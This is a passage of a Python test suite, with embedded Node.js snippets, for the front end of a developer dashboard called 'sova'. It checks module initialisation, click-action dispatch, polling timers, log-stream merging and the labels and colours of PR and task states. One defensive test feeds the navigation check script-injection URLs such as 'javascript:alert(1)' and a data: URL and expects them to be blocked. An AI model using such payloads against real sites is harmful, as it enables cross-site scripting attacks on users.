const list = {
  html: '', style: {},
  classList: { add() {}, remove() {}, toggle() {}, contains: () => false },
  get innerHTML() { return this.html; }, set innerHTML(v) { this.html = v; },
};
const baseGetElementById = doc.getElementById;
const panel = { getAttribute: (n) => (n === 'data-github-user' ? 'octocat' : null) };
doc.getElementById = (id) => (id === 'pr-tracker-list' ? list : id === 'pr-tracker' ? panel : baseGetElementById(id));
const clickHandlers = [];
doc.body.addEventListener = (type, fn) => { if (type === 'click') clickHandlers.push(fn); };
(await load('actions')).init();
const polled = [];
globalThis.visibilityAwarePoll = (fn) => { polled.push(fn); return { id: null }; };
const pr = (number, extra) => Object.assign({
  number, title: 't' + number, computed_state: 'draft', ci_status: 'pending', age_seconds: 60,
  state_label: 'Draft PR', state_color: 'gray', is_draft: true, author: 'someone', assignees: [],
}, extra);
globalThis.fetch = (url) => {
  if (url.includes('/prs/open')) {
    return Promise.resolve({ ok: true, json: () => Promise.resolve({ prs: [
      pr(1, { author: 'octocat' }),
      pr(2, { author: 'someone', assignees: ['OctoCat'] }),
      pr(3, { author: null, assignees: ['octocat'] }),
      pr(4, { author: 'OCTOCAT', assignees: ['octocat'] }),
      pr(5, { author: 'someone', assignees: ['other'] }),
      pr(6, { author: 'someone', assignees: undefined }),
      pr(7, { author: 'someone', assignees: null }),
    ] }) });
  }
  return Promise.resolve({
    ok: true,
    json: () => Promise.resolve({ items: [], github_user: 'octocat', slots_available: 1, max_concurrent: 2 }),
  });
};
console.warn = () => {};
(await load('pr-tracker')).init();
await polled[0]();
const click = (action, args) => {
  const attrs = { 'data-action': action, 'data-args': JSON.stringify(args) };
  const node = { getAttribute: (n) => attrs[n] ?? null };
  clickHandlers.forEach((fn) => fn({ target: { closest: () => node }, stopPropagation() {} }));
};
click('set-pr-filter', ['mine']);
out.mine = [];
for (let n = 1; n <= 7; n++) {
  const hits = list.html.split('PR #' + n + '<').length - 1;
  if (hits) out.mine.push([n, hits]);
}
process.stdout.write(JSON.stringify(out));
"""


class TestAgentsPageMarkup:
    def test_template_has_no_inline_script_logic_or_handlers(self) -> None:
        html = _WORK_TEMPLATE.read_text(encoding="utf-8")
        assert not re.search(r"\son(?:click|change|input|keydown|error)=", html)
        assert "function " not in html
        scripts = re.findall(r"<script\b[^>]*>(.*?)</script>", html, re.DOTALL)
        assert scripts == [""]
        assert '<script type="module" src="/static/js/pages/work/index.js"></script>' in html

    @pytest.mark.parametrize("name", _PAGE_MODULES)
    def test_each_module_is_imported_and_initialised(self, name: str) -> None:
        entry = _WORK_ENTRY.read_text(encoding="utf-8")
        imported = {(_WORK_ENTRY.parent / spec).resolve() for spec in re.findall(r"from '([^']+)'", entry)}
        assert (_PAGES_JS / f"{name}.js").resolve() in imported
        # The issue search takes options (Home runs it with its own); the Work page calls it with none.
        assert re.search(r"export function init\((opts)?\) \{", _module_source(name))

    def test_each_init_runs_isolated_with_actions_first(self) -> None:
        """One module throwing during init() must not stop the modules after it from starting: initPageModules()
        (core/page.js) runs each in its own try/catch."""
        script = _WORK_ENTRY.read_text(encoding="utf-8")
        assert "initPageModules('work', [" in script
        order = re.findall(r"\['([\w-]+)', init\w+\]", script)
        assert order[0] == "actions", "the others register their click handlers into it"
        assert order == ["actions", *(label for label, _path in _PAGE_MODULE_ENTRIES)]
        assert not re.search(r"^init\w+\(\);$", script, re.MULTILINE), "a bare init call runs outside the guard"
        # A classic core global, not an import: _core_scripts.html loads core/page.js before any page module.
        assert "initPageModules" not in "".join(re.findall(r"^import .*$", script, re.MULTILINE))
        assert '<script src="/static/js/core/page.js"></script>' in (
            DASHBOARD_DIR / "templates" / "_core_scripts.html"
        ).read_text(encoding="utf-8")

    def test_init_page_modules_runs_the_inits_after_one_that_throws(self) -> None:
        """core/page.js's guard itself, run under node: the second init throws, the first and third still run, and
        the failure is logged with the page and module name."""
        require_node("node is required to run core/page.js")
        script = (
            core_js("page.js")
            + """
const ran = [];
const logged = [];
console.error = (...args) => { logged.push(String(args[0])); };
initPageModules('work', [
  ['a', () => ran.push('a')],
  ['b', () => { throw new Error('boom'); }],
  ['c', () => ran.push('c')],
]);
process.stdout.write(JSON.stringify({ ran, logged }));
"""
        )
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == {"ran": ["a", "c"], "logged": ["work page: b init failed"]}

    def test_render_utils_is_a_stateless_leaf_without_an_init(self) -> None:
        """The one page module exempt from the init() rule: pure helpers, nothing to start, no sibling imports."""
        source = _module_source("render-utils")
        assert "export function init(" not in source
        assert not re.search(r"^import\b", source, re.MULTILINE)
        assert "Stateless" in source

    def test_template_is_a_small_shell(self) -> None:
        assert len(_WORK_TEMPLATE.read_text(encoding="utf-8").splitlines()) < 400

    @pytest.mark.parametrize("name", ["control.html", "tasks.html", "overview.html", "runs.html"])
    def test_orphaned_templates_stay_deleted(self, name: str) -> None:
        assert not (_TEMPLATES / name).exists()

    def test_no_module_exports_a_mutable_binding(self) -> None:
        """Another module changing a value this one owns goes through a function here (a getter, or a
        prune/set helper), never through an exported `var`/`let` it can reassign or delete keys from."""
        for name, source in _all_page_sources().items():
            assert not re.search(r"^export\s+(?:var|let)\b", source, re.MULTILINE), name


class TestDelegatedActions:
    @staticmethod
    def _emitted_actions() -> set[str]:
        emitted: set[str] = set()
        html = _WORK_TEMPLATE.read_text(encoding="utf-8")
        emitted.update(re.findall(r'data-action="([\w-]+)"', html))
        for source in _all_page_sources().values():
            emitted.update(re.findall(r"actionAttrs\('([\w-]+)'", source))
            emitted.update(re.findall(r'data-action="([\w-]+)"', source))
            emitted.update(re.findall(r"_btn\([^,]+, [^,]+, '([\w-]+)'", source))
        return emitted

    @staticmethod
    def _registered_actions() -> set[str]:
        registered: set[str] = set()
        for source in _all_page_sources().values():
            for block in re.findall(r"registerActions\(\{(.*?)\n  \}\);", source, re.DOTALL):
                registered.update(re.findall(r"^    '([\w-]+)':", block, re.MULTILINE))
        return registered

    def test_every_emitted_action_has_a_handler(self) -> None:
        missing = self._emitted_actions() - self._registered_actions()
        assert not missing, f"data-action names with no registered handler: {sorted(missing)}"

    def test_history_rows_emit_only_actions_their_module_or_actions_js_owns(self) -> None:
        """A control inside a history row wins the click over the row's `navigate`, so every action it names must be
        one history.js registers itself or the generic `stop`/`navigate` pair actions.js owns (never a card handler).
        The one deliberate exception is `rerun`, registered by launch-modal.js: it reads `data-run-id` and stops
        propagation, so it is safe inside a row, and the assertion below pins that owner."""
        history = _module_source("history")
        emitted = set(re.findall(r"actionAttrs\('([\w-]+)'", history)) | set(
            re.findall(r'data-action="([\w-]+)"', history)
        )
        owned: set[str] = set()
        for block in re.findall(r"registerActions\(\{(.*?)\n  \}\);", history, re.DOTALL):
            owned.update(re.findall(r"^    '([\w-]+)':", block, re.MULTILINE))
        owned |= {"stop", "navigate"}
        assert emitted <= owned | {"rerun"}, sorted(emitted - owned)
        assert "'rerun':" in _module_source("launch-modal")
        actions = _DISPATCHER_JS.read_text(encoding="utf-8")
        assert "'stop': function(el, e) { e.stopPropagation(); }" in actions

    def test_no_handler_is_registered_twice(self) -> None:
        names: list[str] = []
        for source in _all_page_sources().values():
            for block in re.findall(r"registerActions\(\{(.*?)\n  \}\);", source, re.DOTALL):
                names.extend(re.findall(r"^    '([\w-]+)':", block, re.MULTILINE))
        assert len(names) == len(set(names))

    def test_generated_markup_has_no_inline_handlers(self) -> None:
        for name, source in _all_page_sources().items():
            assert not re.search(r"\bon(?:click|change|input|keydown|error)=", source), name

    def test_handler_table_has_no_inherited_names(self) -> None:
        """A data-action of `constructor` or `toString` must not resolve to an Object.prototype member."""
        assert "var _handlers = Object.create(null);" in _DISPATCHER_JS.read_text(encoding="utf-8")

    def test_dispatcher_resolves_the_closest_action_on_body(self) -> None:
        source = _DISPATCHER_JS.read_text(encoding="utf-8")
        assert "e.target.closest('[data-action]')" in source
        assert "document.body.addEventListener('click', _dispatch)" in source

    def test_arguments_travel_as_escaped_json(self) -> None:
        source = _DISPATCHER_JS.read_text(encoding="utf-8")
        assert "escapeHtml(JSON.stringify(args))" in source
        assert "JSON.parse(raw)" in source

    def test_malformed_arguments_are_reported_not_thrown(self) -> None:
        source = _DISPATCHER_JS.read_text(encoding="utf-8")
        assert "console.error('Malformed data-args for data-action'" in source
        assert source.index("try {") < source.index("JSON.parse(raw)") < source.index("} catch (err) {")

    def test_init_adds_the_body_listener_once(self) -> None:
        """A page that starts two module groups must not dispatch every click twice."""
        source = _DISPATCHER_JS.read_text(encoding="utf-8")
        init = source[source.index("export function init() {") :]
        assert init.index("if (_started) return;") < init.index("document.body.addEventListener('click', _dispatch)")

    def test_a_name_registered_again_with_another_handler_is_reported(self) -> None:
        source = _DISPATCHER_JS.read_text(encoding="utf-8")
        assert "_handlers[name] && _handlers[name] !== map[name]" in source
        assert "console.warn('data-action registered twice" in source

    @pytest.mark.parametrize(
        ("url", "allowed"),
        [
            ("/p/sova/work/12", "http://dash.test/p/sova/work/12"),
            ("https://github.com/o/r/pull/3", "https://github.com/o/r/pull/3"),
            ("javascript:alert(1)", None),
            (" JavaScript:alert(1)", None),
            ("data:text/html,x", None),
            ("", None),
        ],
    )
    def test_navigate_follows_only_http_urls(self, url: str, allowed: str | None) -> None:
        require_node("node is required to run the dispatcher's URL check")
        source = _DISPATCHER_JS.read_text(encoding="utf-8")
        start = source.index("export function safeNavigationUrl(")
        fn = _strip_exports(source[start : source.index("\n}\n", start) + 3])
        script = (
            "globalThis.window = { location: { href: 'http://dash.test/p/sova/queue' } };\n"
            + fn
            + "console.log(JSON.stringify(safeNavigationUrl(process.argv[1])));"
        )
        proc = subprocess.run(["node", "-e", script, url], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        assert json.loads(proc.stdout) == allowed
        assert "var target = safeNavigationUrl(url);" in source


class TestPollingUsesVisibilityAwarePoll:
    def test_no_raw_interval_timers_remain(self) -> None:
        for name, source in _all_page_sources().items():
            assert "setInterval(" not in source, name

    @pytest.mark.parametrize(
        ("module", "fn", "interval_ms"),
        [
            ("pr-tracker", "loadPrTracker", 30000),
            ("live-status", "_pollDuringStatusOutage", 2000),
            ("live-status", "checkMemoryPressure", 5000),
            ("live-status", "checkInterrupted", 30000),
        ],
    )
    def test_cadence_is_unchanged(self, module: str, fn: str, interval_ms: int) -> None:
        source = _module_source(module)
        pattern = rf"visibilityAwarePoll\({fn}, (\w+)[,)]"
        match = re.search(pattern, source)
        assert match, f"{fn} is not polled through visibilityAwarePoll in {module}.js"
        value = match.group(1)
        if value == "_WS_FALLBACK_POLL_MS":
            value = re.search(r"var _WS_FALLBACK_POLL_MS = (\d+);", source).group(1)  # type: ignore[union-attr]
        assert int(value) == interval_ms

    def test_the_only_raw_timeouts_are_the_documented_exceptions(self) -> None:
        """Every poll goes through visibilityAwarePoll except pollLogs()'s backoff chain. The other raw
        timeouts are one-shot debounces (the Work page's issue search, and the board's wait for a swipe between stages
        to settle under 768 px, among them), the history's one-shot wait for
        the board before a linked scroll, a fetch abort, and the Work board's single retry after a failed load (it
        arms the next one only by failing again), none of which reschedules itself on success. A new
        self-rescheduling setTimeout elsewhere fails here instead of passing as an undocumented poller."""
        found = {
            (name, line.strip())
            for name, source in _all_page_sources().items()
            for line in source.splitlines()
            if "setTimeout(" in line and not line.lstrip().startswith("//")
        }
        assert found == {
            ("agent-cards", "_completedCleanupTimer = setTimeout(function() {"),
            ("live-status", "_agentsRefreshTimer = setTimeout(function() {"),
            ("work/board", "var timer = setTimeout(function() { ctrl.abort(); }, _LOAD_TIMEOUT_MS);"),
            ("work/board", "_stageScrollTimer = setTimeout(function() {"),
            ("work/board", "_retryTimer = setTimeout(function() {"),
            ("work/search", "_timer = setTimeout(function() { _search(query); }, _DEBOUNCE_MS);"),
            ("history", "_refreshTimer = setTimeout(function() {"),
            (
                "work/header",
                "_crRereadTimer = setTimeout(function() { _crRereadTimer = null; _loadCodeRabbit(); }, _CR_REREAD_MS);",
            ),
            (
                "history",
                "setTimeout(function() { _boardDrawn = true; _scrollToLinked(); }, _LINKED_SCROLL_BOARD_WAIT_MS);",
            ),
            (
                "history",
                "_numberTimer = setTimeout(function() { _numberTimer = null; "
                "_state.number = typed; _reload(); }, 300);",
            ),
        }
        # The shared output helper owns the one self-rescheduling chain (poll()), the backfill deadline and the
        # stream's connect wait.
        helper = _OUTPUT_STREAM_JS
        timeouts = [
            line.strip() for line in helper.splitlines() if "setTimeout(" in line and not line.lstrip().startswith("//")
        ]
        assert timeouts == [
            "if (isCurrent()) pollTimer = setTimeout(poll, backoffMs);",
            "var deadline = setTimeout(function() { controller.abort(); }, _OUTPUT_BACKFILL_TIMEOUT_MS);",
            "resume.connectTimer = setTimeout(function() {",
        ]

    def test_output_poll_drops_a_response_for_a_run_no_longer_shown(self) -> None:
        body = _js_function(_OUTPUT_STREAM_JS, "async function poll()")
        assert "var gen = pollGen;" in body
        assert "id === runId && gen === pollGen && !document.hidden" in body
        assert body.count("if (!isCurrent()) return;") == 3, (
            "every await continuation (the read, the re-read after the agent left memory) and the failure path "
            "must drop a stale poll"
        )
        assert "if (isCurrent()) pollTimer" in body

    def test_every_poll_chain_stop_bumps_the_generation(self) -> None:
        """A fetch in flight cannot be cancelled, so the hide, stop and restart paths must all invalidate it."""
        assert "pollGen++" in _js_function(_OUTPUT_STREAM_JS, "function cancelPolling()")
        for fn in ("function startPolling(once, afterServerDone)", "function stop()"):
            assert "cancelPolling();" in _js_function(_OUTPUT_STREAM_JS, fn), fn
        handler = _js_function(_OUTPUT_STREAM_JS, "function onVisibility()")
        assert "cancelPolling();" in handler[: handler.index("} else")]

    def test_resume_opens_the_stream_before_the_backfill_lands(self) -> None:
        """The backfill runs only once the stream reports it is subscribed, and the stream holds its lines meanwhile."""
        resume = _js_function(_OUTPUT_STREAM_JS, "function openStream(id)")
        assert "{ holding: true, held: [], connectedSeq: null, done: false, connectTimer: null }" in resume
        assert "connect(id, " in resume
        assert "since=0" not in resume
        connect = _js_function(_OUTPUT_STREAM_JS, "function connect(id, resume)")
        assert "addEventListener('connected'" in connect
        assert "resume.held.push(line)" in connect
        reconcile = _js_function(_OUTPUT_STREAM_JS, "async function reconcile(id, es, resume)")
        assert "/output?since=0" in reconcile
        assert "_outputOverlap(snapshot, resume.held, resume.connectedSeq, snapshotSeq)" in reconcile

    def test_first_open_of_a_running_agent_backfills_like_a_tab_return(self) -> None:
        view = _js_function(_module_source("log-viewer"), "function viewLogs(runId, runStatus)")
        assert "_logStream.start(runId, runStatus);" in view
        start = _js_function(_OUTPUT_STREAM_JS, "function start(id, runStatus)")
        assert "else openStream(id);" in start, "a bare connect would show only lines written after the click"

    @pytest.mark.parametrize(
        ("snapshot", "held", "connected_seq", "snapshot_seq", "expected"),
        [
            # No sequence numbers (a server that sends none, or an agent no longer in memory): text matching.
            (["a", "b", "c"], ["c", "d"], None, None, 1),
            (["x", "a", "b"], ["a", "b", "c"], None, None, 2),
            (["a", "b"], ["c"], None, None, 0),
            ([], ["a"], None, None, 0),
            (["a"], [], None, None, 0),
            (["a", "b"], ["a", "b"], None, None, 2),
            (["b", "a"], ["a"], 3, None, 1),
            (["b", "a"], ["a"], None, 3, 1),
            # Sequence numbers: exact, whatever the text. The snapshot holds every line before snapshot_seq and
            # the stream sent every line from connected_seq on.
            (["x", "a", "a"], ["a", "a"], 3, 3, 0),
            (["p", "dot", "dot", "dot"], ["dot", "dot", "dot"], 2, 4, 2),
            (["a", "b", "c"], ["c", "d"], 2, 3, 1),
            (["a"], ["b"], 5, 99, 1),
            (["a"], ["b", "c"], 5, 3, 0),
        ],
    )
    def test_overlap_between_backfill_tail_and_held_lines(
        self, snapshot: list[str], held: list[str], connected_seq: int | None, snapshot_seq: int | None, expected: int
    ) -> None:
        """A line written between the subscription and the snapshot is in both; only that one is dropped."""
        require_node("node is required to run the log overlap helper")
        fn = _js_function(_CORE_JS, "function _outputOverlap(snapshot, held, connectedSeq, snapshotSeq)")
        args = ", ".join(
            json.dumps(v)
            for v in (snapshot, [{"text": text, "time": None} for text in held], connected_seq, snapshot_seq)
        )
        proc = subprocess.run(
            ["node", "-e", f"{fn}\nconsole.log(_outputOverlap({args}));"],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        assert proc.returncode == 0, proc.stderr
        assert int(proc.stdout.strip()) == expected

    def test_failed_pr_poll_keeps_the_list_but_marks_it_stale(self) -> None:
        source = _module_source("pr-tracker")
        body = source[source.index("async function loadPrTracker()") :]
        body = body[: body.index("\n}\n")]
        assert "markRefresh('pr-tracker', true," in body.split("} catch (e) {")[0]
        assert "markRefresh('pr-tracker', false," in body.split("} catch (e) {")[1]
        assert 'id="pr-tracker-stale"' in _WORK_TEMPLATE.read_text(encoding="utf-8")

    def test_hidden_tab_handler_leaves_pollers_to_the_helper(self) -> None:
        source = _module_source("live-status")
        handler = source[source.index("document.addEventListener('visibilitychange'") :]
        for fn in ("loadPrTracker", "loadKanban", "checkMemoryPressure", "checkInterrupted"):
            assert fn not in handler


class TestStateDisplayHasOneSource:
    def test_work_item_states_all_have_a_label_and_a_token(self) -> None:
        for state in WorkItemState:
            assert state_label(state) == WORK_ITEM_STATES[state].label
            assert state_color(state) == WORK_ITEM_STATES[state].color

    def test_pr_and_tracker_states_resolve(self) -> None:
        assert state_label("approved_ci_green") == "Ready to Merge"
        assert state_color("approved_ci_green") == "green-strong"
        assert state_label("in_review") == "In Review"
        assert state_color("in_review") == "green"
        assert state_label("on_qa") == "On QA"
        assert state_color("on_qa") == "peach"

    def test_ready_to_merge_is_one_color_on_every_surface(self) -> None:
        """The PR tracker row (a PR state) and the task card's PR badge (a work item state) share a shade."""
        assert state_color("approved_ci_green") == state_color(WorkItemState.PR_READY_TO_MERGE)
        assert state_label("approved_ci_green") == state_label(WorkItemState.PR_READY_TO_MERGE)

    def test_approved_and_ready_to_merge_stay_apart(self) -> None:
        """An approved PR with CI not green must not look like one that can be merged."""
        assert state_color("approved") != state_color("approved_ci_green")
        assert (state_label("approved"), state_label("approved_ci_green")) == ("Approved", "Ready to Merge")

    @staticmethod
    def _canvas_hex(tokens: list[str]) -> list[str]:
        """stateHex() for each token, with SOVA_COLORS built by the core's own initColors() from style.css values."""
        require_node("node is required to run stateHex")
        css = (_STATIC / "style.css").read_text(encoding="utf-8")
        variables = dict(re.findall(r"(--ctp-[\w-]+):\s*(#[0-9a-fA-F]{6})", css))
        init = _CORE_JS[
            _CORE_JS.index("function initColors(") : _CORE_JS.index("\n}\n", _CORE_JS.index("function initColors("))
        ]
        hex_keys = _CORE_JS[
            _CORE_JS.index("var _STATE_HEX_KEYS") : _CORE_JS.index("\n}\n", _CORE_JS.index("function stateHex("))
        ]
        colors = _CORE_JS[
            _CORE_JS.index("var _SOVA_COLOR_FALLBACK") : _CORE_JS.index("\n}\n", _CORE_JS.index("function sovaColor("))
        ]
        script = (
            f"globalThis.window = globalThis; const vars = {json.dumps(variables)};"
            "\nfunction getCSSVar(name) { return vars[name] || ''; }"
            f"\n{colors}\n}}\n{init}\n}}\n{hex_keys}\n}}\ninitColors();"
            f"\nconsole.log(JSON.stringify({json.dumps(tokens)}.map(stateHex)));"
        )
        proc = subprocess.run(["node", "-e", script], capture_output=True, text=True, timeout=30, check=False)
        assert proc.returncode == 0, proc.stderr
        return json.loads(proc.stdout)

    def test_states_that_must_be_told_apart_on_the_graph_get_different_canvas_colors(self) -> None:
        """The graph and its legend draw tokens as hex, so two tokens sharing one hex merge two states."""
        in_review, done = (state_color(s) for s in ("in_review", "done"))
        approved, ready = (state_color(s) for s in ("approved", "approved_ci_green"))
        first = self._canvas_hex([in_review, done])
        second = self._canvas_hex([approved, ready])
        assert first[0] != first[1], "a node still in review must not look finished"
        assert second[0] != second[1], "an approved PR must not look mergeable"

    def test_every_color_token_has_its_own_canvas_hex(self) -> None:
        tokens = sorted(COLOR_TOKENS)
        hexes = self._canvas_hex(tokens)
        assert all(re.fullmatch(r"#[0-9a-fA-F]{6}", h) for h in hexes), dict(zip(tokens, hexes))
        assert len(set(hexes)) == len(tokens), dict(zip(tokens, hexes))

    def test_lifecycle_neighbours_do_not_share_a_color(self) -> None:
        assert len({state_color("in_progress"), state_color("in_review"), state_color("on_qa")}) == 3

    def test_no_label_is_drawn_in_two_colors(self) -> None:
        """ "In Review" is the tracker state and "Review Addressed" the PR state: one label, one color."""
        by_label: dict[str, set[str]] = {}
        for state in (*WorkItemState, *work_state._PR_STATE_DISPLAY, *TASK_ONLY_STATES):
            value = state.value if isinstance(state, WorkItemState) else state
            by_label.setdefault(state_label(value), set()).add(state_color(value))
        assert {label: colors for label, colors in by_label.items() if len(colors) > 1} == {}

    @pytest.mark.parametrize(
        ("computed_state", "work_item_state"),
        [
            ("draft", WorkItemState.PR_DRAFT),
            ("conflicted", WorkItemState.PR_CONFLICTED),
            ("ci_running", WorkItemState.PR_CI_RUNNING),
            ("ci_failed", WorkItemState.PR_CI_FAILED),
            ("changes_requested", WorkItemState.PR_EXTERNAL_CHANGES),
            ("approved_ci_green", WorkItemState.PR_READY_TO_MERGE),
            ("review_addressed", WorkItemState.PR_REVIEW_ADDRESSED),
            ("awaiting_review", WorkItemState.PR_AWAITING_REVIEW),
        ],
    )
    def test_pr_state_color_is_read_from_its_work_item_state(
        self, computed_state: str, work_item_state: WorkItemState
    ) -> None:
        assert state_color(computed_state) == state_color(work_item_state)

    @pytest.mark.parametrize(("computed_state", "work_item_state"), sorted(work_state._PR_STATE_WORK_ITEM.items()))
    def test_pr_state_label_is_read_from_its_work_item_state(
        self, computed_state: str, work_item_state: WorkItemState
    ) -> None:
        """The PR row and the task card showing that PR say the same thing."""
        assert state_label(computed_state) == state_label(work_item_state)

    def test_every_computed_pr_state_is_registered(self) -> None:
        for member in pr_state.ComputedPRState:
            assert member.value in work_state._PR_STATE_DISPLAY, member

    def test_every_tracker_state_is_registered(self) -> None:
        for member in TaskState:
            assert work_state._state_meta(member.value) is not None, member

    def test_tracker_table_holds_exactly_the_states_work_item_state_lacks(self) -> None:
        """A tracker-only entry for a state the adapters never emit would read as if it flowed through the API."""
        lacking = {member.value for member in TaskState} - {member.value for member in WorkItemState}
        assert set(TASK_ONLY_STATES) == lacking

    def test_unknown_state_is_visible_not_blank(self) -> None:
        assert state_label("dependency_graph_pseudo_state") == "Dependency Graph Pseudo State"
        assert state_color("dependency_graph_pseudo_state") == "gray"
        assert state_label("") == "Unknown"
        assert state_color("") == "gray"

    def test_unregistered_state_is_logged_once(self) -> None:
        import structlog

        work_state._reported_unknown_states.discard("brand_new_state")
        with structlog.testing.capture_logs() as logs:
            for _ in range(3):
                state_label("brand_new_state")
                state_color("brand_new_state")
        events = [entry for entry in logs if entry["event"] == "work_state.unregistered_state"]
        assert [entry["state"] for entry in events] == ["brand_new_state"]

    def test_empty_state_is_not_reported_as_unregistered(self) -> None:
        import structlog

        with structlog.testing.capture_logs() as logs:
            state_label("")
            state_color("")
        assert not [entry for entry in logs if entry["event"] == "work_state.unregistered_state"]

    def test_every_token_resolves_to_a_hex_key(self) -> None:
        match = re.search(r"var _STATE_HEX_KEYS = \{(.*?)\n\};", _CORE_JS, re.DOTALL)
        assert match
        hex_tokens = set(re.findall(r"'([\w-]+)':", match.group(1)))
        badge = re.search(r"var STATE_BADGE_CLASSES = \{(.*?)\n\};", _CORE_JS, re.DOTALL)
        assert badge
        assert set(re.findall(r"^\s*'([\w-]+)':", badge.group(1), re.MULTILINE)) <= hex_tokens

    def test_pr_state_keeps_no_label_table_of_its_own(self) -> None:
        assert not hasattr(pr_state, "_STATE_LABELS")

    def test_client_keeps_no_state_color_tables(self) -> None:
        for name in ("PR_STATE_COLORS", "ISSUE_STATE_COLORS", "prStateBadgeColor", "issueStateColor"):
            assert name not in _CORE_JS
        supervisor = page_source("supervisor")
        assert "function stateColor(" not in supervisor
        assert "function prStateColor(" not in supervisor
        assert "stateLabels" not in page_source("queue")


class TestStatePayloads:
    def test_pr_row_carries_label_and_color(self) -> None:
        computed = pr_state.ComputedPRState.CI_FAILED.value
        assert state_label(computed) == "CI Failed"
        assert state_color(computed) == "red"

    def test_graph_nodes_are_enriched(self) -> None:
        from sova.dashboard.routers.dependencies import _enrich_with_state_display

        graph = {
            "nodes": [
                {"id": 1, "state": "in_progress", "pr_state": "conflicted"},
                {"id": 2, "state": "closed"},
                {"id": 3, "state": "never_seen_before"},
            ]
        }
        _enrich_with_state_display(graph)
        first, second, third = graph["nodes"]
        assert (first["state_label"], first["state_color"]) == ("In Progress", "blue")
        assert (second["state_label"], second["state_color"]) == ("Closed", "gray")
        assert (third["state_label"], third["state_color"]) == ("Never Seen Before", "gray")

    def test_triaged_node_is_not_drawn_in_an_awaiting_color(self) -> None:
        """Graph dots come from the work item palette, and the legend no longer hard-codes a second meaning."""
        from sova.dashboard.routers.dependencies import _enrich_with_state_display

        graph = {"nodes": [{"id": 1, "state": "triaged"}, {"id": 2, "state": "researched"}]}
        _enrich_with_state_display(graph)
        triaged, researched = graph["nodes"]
        assert (triaged["state_label"], triaged["state_color"]) == ("Triaged", "yellow")
        assert (researched["state_label"], researched["state_color"]) == ("Researched", "purple")

    async def test_graph_pr_label_and_color_come_from_the_same_state(self) -> None:
        """A review_addressed PR reads "Review Addressed" in lavender, as on the Agents page, not the collapsed blue."""
        from sova.dashboard.routers.dependencies import _fetch_pr_map

        prs = [
            {
                "number": 42,
                "url": "u",
                "computed_state": "review_addressed",
                "state_label": "Stale Label",
                "linked_issues": [10],
            },
            {"number": 43, "url": "u", "computed_state": "approved", "linked_issues": [20]},
        ]
        with patch("sova.work.pr_state.list_open_prs_with_state", return_value=prs):
            result = await _fetch_pr_map(Path("/project"))

        assert result[10]["pr_state"] == "awaiting_review"
        assert result[10]["pr_state_label"] == state_label("review_addressed") == "Review Addressed"
        assert result[10]["pr_state_color"] == state_color("review_addressed") == "lavender"
        assert result[20]["pr_state_label"] == "Approved"
        assert result[20]["pr_state_color"] == state_color("approved")

    async def test_task_issue_list_carries_label_and_color(self) -> None:
        from sova.dashboard.routers import tasks as tasks_router

        adapter = MagicMock()
        adapter.list_tasks = AsyncMock(
            return_value=[
                Task(id="7", title="t", state=TaskState.TRIAGED),
                Task(id="8", title="u", state=TaskState.IN_REVIEW),
            ]
        )
        with (
            patch.dict(tasks_router._issues_cache, clear=True),
            patch("sova.dashboard.routers.tasks.load_config"),
            patch("sova.adapters.create_adapter", return_value=adapter),
        ):
            payload = await tasks_router.list_issues(Path("/project"))

        triaged, in_review = payload["issues"]
        assert (triaged["state"], triaged["state_label"], triaged["state_color"]) == ("triaged", "Triaged", "yellow")
        assert (in_review["state_label"], in_review["state_color"]) == ("In Review", "green")

    def test_work_item_pr_details_carry_a_color(self) -> None:
        from sova.dashboard.services.work_item_service import _format_pr_details

        details = _format_pr_details({"number": 7, "computed_state": "approved", "state_label": "Approved"})
        assert details["state_color"] == "green"

    def test_work_item_pr_details_without_a_computed_state_show_no_label(self) -> None:
        """ "Unknown" beside a PR with no state would read as a real state; the pre-existing blank is kept."""
        from sova.dashboard.services.work_item_service import _format_pr_details

        details = _format_pr_details({"number": 7})
        assert (details["computed_state"], details["state_label"], details["state_color"]) == ("", "", "")

    def test_work_item_pr_details_label_and_color_share_one_source(self) -> None:
        """A PR dict whose own state_label is missing or stale cannot pair a blank label with a valid color."""
        from sova.dashboard.services.work_item_service import _format_pr_details

        for pr in (
            {"number": 7, "computed_state": "review_addressed"},
            {"number": 7, "computed_state": "review_addressed", "state_label": "Stale"},
        ):
            details = _format_pr_details(pr)
            assert details["state_label"] == "Review Addressed"
            assert details["state_color"] == "lavender"


# The component helpers (#1053), JS twins of the _components.html macros, plus the color-token accessor.
_COMPONENT_HELPERS = ("sovaBtn", "badgeHtml", "emptyStateHtml", "statCardHtml", "sovaColor")


class TestSharedHelpersHaveOneDefinition:
    @pytest.mark.parametrize(
        "name",
        [
            "escapeHtml",
            "timeAgo",
            "setText",
            "renderSectionError",
            "statusBadge",
            "formatCpuPercent",
            "formatCpuCores",
            *_COMPONENT_HELPERS,
        ],
    )
    def test_defined_once_in_the_core_and_nowhere_else(self, name: str) -> None:
        assert len(re.findall(rf"^function {name}\(", _CORE_JS, re.MULTILINE)) == 1
        for path in [*_TEMPLATES.glob("*.html"), *_STATIC.glob("*.js"), *(_STATIC / "js").rglob("*.js")]:
            if is_core_js(path):
                continue
            source = path.read_text(encoding="utf-8")
            assert not re.search(rf"function {name}\(", source), f"{path.name} redefines {name}"

    def test_esc_alias_is_declared_once_in_the_core(self) -> None:
        assert len(re.findall(r"^var esc = escapeHtml;$", _CORE_JS, re.MULTILINE)) == 1
        for path in [*_TEMPLATES.glob("*.html"), *_STATIC.glob("*.js"), *(_STATIC / "js").rglob("*.js")]:
            if is_core_js(path):
                continue
            source = path.read_text(encoding="utf-8")
            assert not re.search(r"\b(?:const|let|var)\s+esc\b", source), f"{path.name} redeclares esc"
            assert not re.search(r"function\s+esc\b", source), f"{path.name} redefines esc"

    @pytest.mark.parametrize(
        "name",
        [
            "esc",
            "escapeHtml",
            "timeAgo",
            "setText",
            "renderSectionError",
            "statusBadge",
            "safeStorageGet",
            *_COMPONENT_HELPERS,
        ],
    )
    def test_no_script_redeclares_a_core_global_lexically(self, name: str) -> None:
        """The core files are classic scripts, so their top-level names are globals. A `const`/`let`/`class` of the same
        name in another classic script or inline template script is a redeclaration SyntaxError that stops that
        whole script, and `node --check` looks at one file at a time so it never sees the clash."""
        pattern = re.compile(rf"(?:^|[;{{}}\s])(?:const|let|class)\s+{name}\b")
        for path in [*_TEMPLATES.glob("*.html"), *_STATIC.glob("*.js"), *(_STATIC / "js").rglob("*.js")]:
